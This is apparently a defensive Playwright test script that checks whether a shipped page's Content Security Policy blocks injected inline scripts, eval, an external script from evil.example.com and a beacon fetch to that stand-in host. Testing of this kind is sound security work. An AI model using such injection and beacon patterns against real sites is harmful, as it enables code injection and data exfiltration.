// Prove the CSP is EFFECTIVE: attempt inline-script, external-script, eval, and
// external fetch injection into the loaded shipped page; record what the browser blocks.
import { chromium } from 'playwright';
const base = process.argv[2] || 'http://127.0.0.1:8099/';
const browser = await chromium.launch();
const page = await browser.newContext().then(c => c.newPage());
const violations = [];
await page.addInitScript(() => {
  window.__v = [];
  document.addEventListener('securitypolicyviolation', e =>
    window.__v.push(`${e.violatedDirective} blocked ${e.blockedURI}`));
});
await page.goto(base, { waitUntil: 'load' });

// Attempt 1: inline <script> that sets a flag — must NOT run under script-src 'self'
const inlineRan = await page.evaluate(() => {
  return new Promise((resolve) => {
    window.__inline = false;
    const s = document.createElement('script');
    s.textContent = 'window.__inline = true;';
    document.body.appendChild(s);
    setTimeout(() => resolve(window.__inline), 200);
  });
});

// Attempt 2: external <script src=evil> — must be blocked by script-src 'self'
await page.evaluate(() => {
  const s = document.createElement('script');
  s.src = 'https://evil.example.com/x.js';
  document.body.appendChild(s);
});

// Attempt 3: eval — under no unsafe-eval, a real inline eval is blocked.
const evalBlocked = await page.evaluate(() => {
  const s = document.createElement('script');
  s.textContent = 'try{ window.__eval = eval("1+1"); }catch(e){ window.__evalErr = String(e); }';
  document.body.appendChild(s);
  return new Promise(r => setTimeout(() => r({ evaled: window.__eval, err: window.__evalErr }), 150));
});

// Attempt 4: external fetch — must be blocked by connect-src 'none'
const fetchResult = await page.evaluate(async () => {
  try { await fetch('https://evil.example.com/beacon'); return 'FETCH SUCCEEDED (BAD)'; }
  catch (e) { return 'blocked: ' + String(e); }
});

await page.waitForTimeout(400);
const v = await page.evaluate(() => window.__v);
console.log('inline script executed?  ', inlineRan, inlineRan ? ' <== BAD' : ' (blocked, GOOD)');
console.log('eval result:              ', JSON.stringify(evalBlocked));
console.log('external fetch result:    ', fetchResult);
console.log('CSP violation events:');
v.forEach(x => console.log('  -', x));
await browser.close();
